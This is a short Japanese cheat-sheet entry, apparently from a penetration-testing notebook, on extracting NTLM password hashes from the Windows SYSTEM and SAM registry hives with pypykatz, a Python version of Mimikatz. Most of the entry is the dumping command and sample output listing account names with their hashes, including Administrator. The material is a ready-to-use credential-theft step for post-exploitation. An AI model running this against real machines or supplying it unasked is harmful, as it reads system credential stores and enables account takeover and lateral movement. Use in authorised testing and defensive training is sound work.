# レジストリのSYSTEとSAMを使って、NTLMハッシュを取得

## Message

Mimikatzのpython版。以下のコマンドは、SYSTEMから暗号化キーを取り出し、SAMを複合して、NTLMハッシュをダンプ。

SYSTEM: `reg query HKLM\SYSTEM`
SAM: `reg query HKLM\SAM`

## Command

```bash batch
pypykatz registry SYSTEM --sam SAM
```

## Result

```bash stdout
============== SYSTEM hive secrets ==============
CurrentControlSet: ControlSet001
Boot Key: f4fb8f729017b7d8a540e99f6dabea79
============== SAM hive secrets ==============
HBoot Key: 9898f0f5c79b1fa7e7bf87bda7069f2010101010101010101010101010101010
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fc525c9683e8fe067095ba2ddc971889:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:6ebaa6d5e6e601996eefe4b6048834c2:::
user:1000:aad3b435b51404eeaad3b435b51404ee:91ef1073f6ae95f5ea6ace91c09a963a:::
admin:1001:aad3b435b51404eeaad3b435b51404ee:a9fdfa038c4b75ebc76dc855dd74f0da:::


```

## Tag

Mimikatz, NTLM, win, priv, NTLM, ハッシュ, hash, pypy
